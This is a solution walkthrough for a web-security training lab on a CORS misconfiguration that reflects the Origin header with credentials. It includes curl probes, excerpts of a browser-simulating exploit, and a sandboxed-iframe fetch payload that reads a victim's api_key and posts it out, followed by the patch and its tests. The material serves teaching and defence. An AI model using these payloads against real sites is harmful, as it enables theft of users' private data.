# Solution — Lab 06.1 CORS: reflected Origin with credentials

> **Spoiler warning.** This is the complete answer. Try the hints in [LAB.md](LAB.md) first.
> **Time to follow along:** 30–45 min · **Where to run it:** any Linux/macOS shell with Python 3 and `curl`. No third-party packages, no browser needed.
> All commands below are run from the lab directory unless stated otherwise:
> `modules/06-web-fundamentals/labs/cors-reflected-origin`

---

## 1. The bug in one paragraph

`vulnerable/server.py`, function `add_cors_headers()` (lines 33–39), copies whatever `Origin` request header arrives into `Access-Control-Allow-Origin` (ACAO) and always adds `Access-Control-Allow-Credentials: true` (ACAC). Those two headers together tell the browser: "the page that made this request, whoever it is, may read this response, even though it was sent with the user's cookies." The session cookie is `SameSite=None` (line 87), so the browser *does* attach it to cross-site requests. Result: any web page alice visits while logged in can call `fetch("/api/account", {credentials: "include"})` and read her `api_key`. The preflight handler `do_OPTIONS()` (lines 41–50) makes it worse by echoing any requested headers and granting `PUT`/`DELETE` to everyone.

## 2. Background you need

Read [Module 06 README, §4 The Same-Origin Policy and §5 CORS in full detail](../../README.md#5-cors-in-full-detail). The short version:

- **Origin** = scheme + host + port. `https://app.bank.example` and `https://evil.example` are different origins.
- The **Same-Origin Policy (SOP)** lets any page *send* requests anywhere, but stops it from *reading* cross-origin responses.
- **CORS** is the server opting out of that read restriction with response headers. The browser, not the server, enforces it.
- For a credentialed request the browser runs the **CORS check** (Fetch spec §4.10):
  1. exactly one ACAO value,
  2. ACAO must equal the page's origin byte for byte (`*` is not allowed with credentials),
  3. ACAC must be exactly `true`.
- **`Origin: null`** is what sandboxed iframes, `data:` URLs and `file:` pages send. Every attacker can produce it.

```
   victim's browser (alice is logged in to the bank API)
   ┌──────────────────────────────────────────────────────────┐
   │ tab: https://evil.example                                │
   │   fetch("http://api/api/account",{credentials:"include"})│
   └───────────────┬──────────────────────────────────────────┘
                   │ Origin: https://evil.example
                   │ Cookie: session=...   (SameSite=None → sent)
                   ▼
           account API ── 200 {"api_key": ...}
                   │ ACAO: https://evil.example   ← reflected!
                   │ ACAC: true
                   ▼
   browser CORS check: ACAO == page origin? yes. ACAC == "true"? yes.
   → JavaScript on evil.example receives the body. Key stolen.
```

## 3. Step-by-step walkthrough

### Step 1 — Start the vulnerable server

```bash
# dir: modules/06-web-fundamentals/labs/cors-reflected-origin
python3 vulnerable/server.py 19061 &
echo $!        # note the PID so you can kill it later
```

The server prints nothing (`log_message` is silenced). It listens on `127.0.0.1:19061` only.

### Step 2 — Log in as alice (first-party)

```bash
curl -si -X POST localhost:19061/login -d '{"username":"alice","password":"alice-pw"}'
```

Real output:
```
HTTP/1.0 200 OK
Server: AccountAPI/1.0 Python/3.13.18
Date: Wed, 23 Dec 2026 20:20:26 GMT
Content-Type: application/json
Content-Length: 12
Set-Cookie: session=2i11DuAFYfZ021qct7Jm0QbFHVfycHja; Path=/; HttpOnly; Secure; SameSite=None

{"ok": true}
```

**What it means:** the server created a random session token and stored `token → "alice"` in the in-memory `SESSIONS` dict. Your token will be different.

**Under the hood:** look at the cookie attributes.
- `HttpOnly`: JavaScript cannot read `document.cookie`. That does *not* help here: the attacker never needs to read the cookie, only to make the browser *send* it.
- `SameSite=None`: the browser attaches the cookie even when the request comes from another site. This is the cookie-side precondition of the attack.

Save the cookie in a shell variable to save typing:
```bash
TOK=$(curl -si -X POST localhost:19061/login -d '{"username":"alice","password":"alice-pw"}' | grep -o 'session=[^;]*')
echo $TOK
```

### Step 3 — Pretend to be an attacker origin

Browsers set `Origin` automatically; `curl` lets us set it by hand to see what the server replies.

```bash
curl -si localhost:19061/api/account -H 'Origin: https://evil.example' -H "Cookie: $TOK"
```

Real output:
```
HTTP/1.0 200 OK
Server: AccountAPI/1.0 Python/3.13.18
Date: Wed, 23 Dec 2026 20:20:26 GMT
Content-Type: application/json
Content-Length: 85
Access-Control-Allow-Origin: https://evil.example
Access-Control-Allow-Credentials: true

{"user": "alice", "email": "alice@bank.example", "api_key": "sk_live_alice_7f3c9a1e"}
```

**What it means:** this is the answer to the LAB.md setup question, "what does the browser conclude?". It concludes: *"evil.example is explicitly allowed to read this credentialed response."* The browser hands the JSON to the attacker's JavaScript.

Note that `curl` always shows you the body. `curl` is not a browser and does not enforce CORS. CORS only protects users *inside a browser*; it is never a server-side access control.

### Step 4 — Try `Origin: null`

```bash
curl -si localhost:19061/api/account -H 'Origin: null' -H "Cookie: $TOK"
```

Real output:
```
HTTP/1.0 200 OK
...
Access-Control-Allow-Origin: null
Access-Control-Allow-Credentials: true

{"user": "alice", "email": "alice@bank.example", "api_key": "sk_live_alice_7f3c9a1e"}
```

**What it means:** even the opaque origin is trusted. An attacker who cannot even host a page on a normal domain can use this:

```html
<iframe sandbox="allow-scripts" srcdoc="<script>
  fetch('https://api.bank.example/api/account',{credentials:'include'})
    .then(r=>r.json()).then(d=>parent.postMessage(d.api_key,'*'))
</script>"></iframe>
```

Answer to Step 3's question, "which real-world pages send `Origin: null`?": sandboxed iframes without `allow-same-origin`, `data:` URLs, `file:` pages opened locally, and some cross-origin redirect chains.

### Step 5 — Look at the preflight

A non-simple request (e.g. `PUT`, or a JSON `Content-Type`, or a custom header) makes the browser ask permission first with `OPTIONS`.

```bash
curl -si -X OPTIONS localhost:19061/api/account \
  -H 'Origin: https://evil.example' \
  -H 'Access-Control-Request-Method: PUT' \
  -H 'Access-Control-Request-Headers: content-type,x-anything'
```

Real output:
```
HTTP/1.0 204 No Content
Server: AccountAPI/1.0 Python/3.13.18
Date: Wed, 23 Dec 2026 20:20:26 GMT
Access-Control-Allow-Origin: https://evil.example
Access-Control-Allow-Credentials: true
Access-Control-Allow-Headers: content-type,x-anything
Access-Control-Allow-Methods: GET, POST, PUT, DELETE
Access-Control-Max-Age: 600
```

**What it means:** the server says yes to everything, including headers it has never heard of (`x-anything`, echoed straight back). An attacker page could therefore also send state-changing `PUT`/`DELETE` requests with any headers, and the browser would cache that permission for 600 s.

### Step 6 — Run the browser-simulating exploit

```bash
python3 exploit/exploit.py 19061; echo "exit code: $?"
```

Real output:
```
[*] attacker page at Origin: https://evil.example
    cookie attached (SameSite allowed it)
    server answered 200
    JS CAN read response: origin reflected/allowed with credentials
    -> stolen api_key = sk_live_alice_7f3c9a1e
[*] attacker page at Origin: null
    cookie attached (SameSite allowed it)
    server answered 200
    JS CAN read response: origin reflected/allowed with credentials
    -> stolen api_key = sk_live_alice_7f3c9a1e
[*] attacker page at Origin: https://app.bank.example.evil.example
    ...
    -> stolen api_key = sk_live_alice_7f3c9a1e
[*] attacker page at Origin: https://evilbank.example
    ...
    -> stolen api_key = sk_live_alice_7f3c9a1e
[*] non-simple PUT from evil.example:
    preflight passed
    cookie attached (SameSite allowed it)
    server answered 501
    JS blocked from reading: expected exactly one ACAO header, got []
EXPLOIT SUCCEEDED (origin https://evilbank.example read sk_live_alice_7f3c9a1e)
exit code: 0
```

**What it means, line by line:**
- `cookie attached (SameSite allowed it)` — decision 1: `SameSite=None` lets the cookie travel cross-site.
- `server answered 200` — the server processed the request as alice. CORS never stops this.
- `JS CAN read response` — decision 3: the CORS check passed, so the attacker's script gets the body.
- All four attacker origins succeed, because the server does no checking at all.
- The `PUT` passes the preflight (decision 2), so the real `PUT` *is sent* with alice's cookie. The server has no `do_PUT`, so Python's `BaseHTTPRequestHandler` replies `501 Unsupported method` without any CORS headers. That's why the read is blocked here; the point is that the *preflight* let it through. On a real API with a `PUT` route, that would be a cross-origin state change.
- The final line names the last origin that succeeded; the exit code `0` means "exploit worked".

Stop the server:
```bash
kill %1        # or: kill <PID from step 1>
```

### Step 7 — Run the same probes against the patched server

```bash
python3 patched/server.py 19061 &
TOK=$(curl -si -X POST localhost:19061/login -d '{"username":"alice","password":"alice-pw"}' | grep -o 'session=[^;]*')
curl -si localhost:19061/api/account -H 'Origin: https://evil.example' -H "Cookie: $TOK"
```

Real output:
```
HTTP/1.0 200 OK
Server: AccountAPI/1.1 Python/3.13.18
Date: Wed, 23 Dec 2026 20:20:33 GMT
Content-Type: application/json
Content-Length: 85
Cache-Control: no-store
Vary: Origin

{"user": "alice", "email": "alice@bank.example", "api_key": "sk_live_alice_7f3c9a1e"}
```

**What it means:** the server *still answers* with the data (curl sees it), but there is **no ACAO header**. A browser running the CORS check fails at rule 1 ("exactly one ACAO value") and throws a `TypeError` in the attacker's JS. The body never reaches the script. This is normal and correct: CORS controls reading in the browser, nothing more.

Now the real front-end:
```bash
curl -si localhost:19061/api/account -H 'Origin: https://app.bank.example' -H "Cookie: $TOK"
```
```
HTTP/1.0 200 OK
...
Cache-Control: no-store
Vary: Origin
Access-Control-Allow-Origin: https://app.bank.example
Access-Control-Allow-Credentials: true

{"user": "alice", "email": "alice@bank.example", "api_key": "sk_live_alice_7f3c9a1e"}
```

And the attacker preflight:
```bash
curl -si -X OPTIONS localhost:19061/api/account -H 'Origin: https://evil.example' -H 'Access-Control-Request-Method: PUT'
```
```
HTTP/1.0 403 Forbidden
Server: AccountAPI/1.1 Python/3.13.18
Date: Wed, 23 Dec 2026 20:20:33 GMT
Vary: Origin
Content-Length: 0
```

Run the exploit and the legit check:
```bash
python3 exploit/exploit.py 19061; echo "exit code: $?"
python3 exploit/exploit.py 19061 --legit; echo "exit code: $?"
kill %1
```
```
[*] attacker page at Origin: https://evil.example
    cookie attached (SameSite allowed it)
    server answered 200
    JS blocked from reading: expected exactly one ACAO header, got []
[*] attacker page at Origin: null
    ...
    JS blocked from reading: expected exactly one ACAO header, got []
...
[*] non-simple PUT from evil.example:
    preflight FAILED (403, expected exactly one ACAO header, got []); actual request never sent
EXPLOIT FAILED
exit code: 1
  cookie attached (SameSite allowed it)
  server answered 200
  JS CAN read response: origin reflected/allowed with credentials
LEGIT CLIENT OK
exit code: 0
```

Notice that the cookie is *still attached* and the server *still answers 200*. The fix only changes whether the browser releases the body to JavaScript. That's exactly why CORS is not a CSRF defence (see §5).

## 4. The exploit, explained line by line

`exploit/exploit.py` uses `exploit/browser_sim.py` so that "success" means "a real browser would hand the data to JS", not just "the server sent a header".

```python
ATTACKER_ORIGINS = [
    "https://evil.example",                  # plain attacker site
    "null",                                  # sandboxed iframe / data: URL / file:
    "https://app.bank.example.evil.example",  # defeats naive "startswith" checks
    "https://evilbank.example",              # defeats naive "endswith('bank.example')"
]
```
Four origins, each beating a different broken fix. If you patch with `startswith`/`endswith`, one of these still wins.

```python
b = Browser()
st, _ = b.first_party(base + "/login", "POST", {"username": "alice", "password": "alice-pw"})
```
The victim logs in normally. `first_party` stores the `Set-Cookie` in the simulated cookie jar, just as alice's real browser would.

```python
r = b.cross_origin_fetch(origin, base + "/api/account")
```
Simulates `fetch(url, {credentials: "include"})` running on a page at `origin`. Inside `browser_sim.py` this does three things in order:

```python
if needs_preflight(method, headers): ...            # decision 2: OPTIONS first?
c = self.jar.header_for(page_origin, url)           # decision 1: SameSite – attach cookie?
ok, why = cors_check(page_origin, h, credentials == "include")   # decision 3: may JS read?
```

The heart of decision 3, faithful to the Fetch spec:
```python
acao_values = headers.get_all("Access-Control-Allow-Origin") or []
if len(acao_values) != 1:
    return False, ...                      # missing or duplicated ACAO → blocked
if not credentials_include and acao == "*":
    return True, ...                       # * only works WITHOUT credentials
if acao != request_origin:                 # byte-for-byte; 'null' matches only 'null'
    return False, ...
if credentials_include and headers.get("Access-Control-Allow-Credentials") != "true":
    return False, ...
```
Answer to LAB.md Step 2 ("why must `*` never be combined with credentials?"): if `*` + credentials were allowed, one lazy header would expose every logged-in user's private data to every site on the internet. The spec forces servers to name the origin explicitly, which is what reflection then (wrongly) automates.

```python
if r["readable"]:
    data = json.loads(r["body"])
    if "api_key" in data:
        stolen = (origin, data["api_key"])
```
Only counts as stolen if the CORS check passed and the body contains the key.

```python
r = b.cross_origin_fetch("https://evil.example", base + "/api/account", "PUT",
                         {"Content-Type": "application/json"}, b"{}")
```
A bonus probe to show the preflight path. It does not affect the exit code.

## 5. The fix, explained

Key diff (`diff -u vulnerable/server.py patched/server.py`, comments trimmed):

```diff
+ALLOWED_ORIGINS = frozenset({"https://app.bank.example"})
+ALLOWED_METHODS = "GET, POST"
+ALLOWED_HEADERS = "Content-Type"
 ...
     def add_cors_headers(self):
+        self.send_header("Vary", "Origin")
         origin = self.headers.get("Origin")
-        if origin:
+        if origin is not None and origin in ALLOWED_ORIGINS:
             self.send_header("Access-Control-Allow-Origin", origin)
             self.send_header("Access-Control-Allow-Credentials", "true")
 
     def do_OPTIONS(self):
-        # Preflight: echo back whatever was asked for. Also a bug.
+        origin = self.headers.get("Origin")
+        if origin not in ALLOWED_ORIGINS:
+            self.send_response(403)
+            self.send_header("Vary", "Origin")
+            self.send_header("Content-Length", "0")
+            self.end_headers()
+            return
         self.send_response(204)
         self.add_cors_headers()
-        req_headers = self.headers.get("Access-Control-Request-Headers")
-        if req_headers:
-            self.send_header("Access-Control-Allow-Headers", req_headers)
-        self.send_header("Access-Control-Allow-Methods", "GET, POST, PUT, DELETE")
+        self.send_header("Access-Control-Allow-Methods", ALLOWED_METHODS)
+        self.send_header("Access-Control-Allow-Headers", ALLOWED_HEADERS)
 ...
     def send_json(self, code, obj, extra_headers=()):
+        self.send_header("Cache-Control", "no-store")
```

| Change | Why it closes the hole |
|---|---|
| `origin in ALLOWED_ORIGINS` (a `frozenset`) | Exact string membership, mirroring the browser's exact comparison. No parsing, so `evilbank.example`, `app.bank.example.evil.example` and `null` all fail. |
| Send no ACAO when not allowed | Missing ACAO = CORS check fails = browser blocks the read. Never send `ACAO: null` or a "default" origin. |
| `Vary: Origin` | The response depends on `Origin`; this tells shared caches to key on it, so a cached `ACAO: https://app.bank.example` response is never served to another origin (or vice versa). |
| Preflight `403` for unknown origins, fixed method/header lists | Non-simple cross-origin requests from attackers are never sent at all. No more echoing arbitrary `Access-Control-Request-Headers`. |
| `Cache-Control: no-store` | Private account data should not be stored by any cache. |

**What it still does NOT cover:**
- **CSRF.** Simple requests (GET, form-encoded POST) are still *sent* with alice's cookie; Step 7 shows `server answered 200` even against the patched server. If an endpoint changes state on a simple request, CORS does nothing. That's Module 08's CSRF lab. The lab deliberately keeps `SameSite=None` so the CORS fix is the only thing that blocks the read; in real life prefer `SameSite=Lax`.
- **XSS on an allowlisted origin.** If `https://app.bank.example` has an XSS bug, the attacker *is* that origin and passes the check.
- **Non-browser clients.** `curl` still reads everything. CORS is not authentication or authorization.
- **Plain-HTTP origins.** If you allowlisted `http://app.bank.example`, a network attacker could inject script into it.

## 6. Verify

```bash
# dir: modules/06-web-fundamentals/labs/cors-reflected-origin
bash test.sh; echo "exit code: $?"
```

Real output (middle trimmed):
```
== exploit vs vulnerable ==
[*] attacker page at Origin: https://evil.example
    cookie attached (SameSite allowed it)
    server answered 200
    JS CAN read response: origin reflected/allowed with credentials
    -> stolen api_key = sk_live_alice_7f3c9a1e
...
EXPLOIT SUCCEEDED (origin https://evilbank.example read sk_live_alice_7f3c9a1e)
== exploit vs patched ==
[*] attacker page at Origin: https://evil.example
    cookie attached (SameSite allowed it)
    server answered 200
    JS blocked from reading: expected exactly one ACAO header, got []
...
[*] non-simple PUT from evil.example:
    preflight FAILED (403, expected exactly one ACAO header, got []); actual request never sent
EXPLOIT FAILED
== legit client vs patched ==
  cookie attached (SameSite allowed it)
  server answered 200
  JS CAN read response: origin reflected/allowed with credentials
LEGIT CLIENT OK
PASS: exploit works on vulnerable, blocked on patched, legit origin still works
exit code: 0
```

`test.sh` requires three things: exploit exit 0 against `vulnerable/`, exit 1 against `patched/`, and the `--legit` run exit 0 against `patched/`. A fix that blocks *everyone* (e.g. removing CORS entirely) would fail the third check.

## 7. If you're stuck / common mistakes

| Symptom | Cause | Fix |
|---|---|---|
| `OSError: [Errno 98] Address already in use` | A server from an earlier step is still running on 19061 | `kill %1`, or `pkill -f "server.py 19061"`, then retry |
| `curl` shows the API key even against `patched/` | Expected. curl does not enforce CORS | Look at the *headers*: no ACAO means a browser would block the read |
| `{"error": "login required"}` | `$TOK` is empty or from a previous server run (sessions live in memory) | Log in again after every server restart and re-set `TOK` |
| Your patch blocks the attack but `test.sh` says `legit=1` | You removed CORS headers for everyone, or misspelled the allowed origin (trailing slash, `http` vs `https`) | Origin has no path: exactly `https://app.bank.example` |
| Your patch uses `endswith("bank.example")` and the exploit still succeeds | `https://evilbank.example` ends with that string | Use an exact-match set; if you must match subdomains, anchor and escape a regex (`^https://([a-z0-9-]+\.)?bank\.example$`) |
| You allowlisted `"null"` "for local testing" | `null` is every sandboxed iframe on the internet | Never allowlist `null` |
| `server answered 501` in the PUT probe | The lab server has no `do_PUT` handler | Not a problem: the point is that the vulnerable *preflight* passed |

## 8. Check your understanding

1. The patched server still answers `200` with the API key to a request with `Origin: https://evil.example`. Why is that not a vulnerability?
   <details><summary>Answer</summary>CORS is enforced by the browser on the <em>response</em>. Without an ACAO header the browser refuses to give the body to the calling page's JavaScript. A non-browser client (curl) could read it, but such a client doesn't have alice's cookie; it would need her credentials, and then it's just alice using her own API.</details>

2. Why can't a server just send `Access-Control-Allow-Origin: *` with `Access-Control-Allow-Credentials: true`?
   <details><summary>Answer</summary>The Fetch spec forbids it: with credentials mode <code>include</code>, ACAO must equal the exact origin. Otherwise one header would expose every logged-in user's data to every site. Reflecting the Origin is a way of reaching the same dangerous result while technically following the rule.</details>

3. An engineer allowlists `["https://app.bank.example", "null"]` so that local HTML files can call the API during development. What can an attacker do?
   <details><summary>Answer</summary>Put a <code>&lt;iframe sandbox="allow-scripts" srcdoc="..."&gt;</code> on any page. The sandboxed iframe has an opaque origin that serializes as <code>null</code>, so the API reflects <code>ACAO: null</code> + credentials and the attacker reads the victim's data.</details>

4. What goes wrong if the patched server forgot `Vary: Origin` and sat behind a shared cache?
   <details><summary>Answer</summary>The cache could store a response with <code>ACAO: https://app.bank.example</code> and serve it to a request from another origin, or store a response without ACAO and serve it to the real front-end (breaking it). The response depends on <code>Origin</code>, so the cache key must include it.</details>

5. Does this patch protect `POST /transfer` with a form-encoded body from being triggered by evil.example?
   <details><summary>Answer</summary>No. That's a simple request: no preflight, the cookie is attached (SameSite=None), and the server executes it. CORS only stops evil.example from reading the reply. You need CSRF defences: SameSite=Lax/Strict cookies, CSRF tokens, or Origin checks on state-changing routes (Module 08).</details>
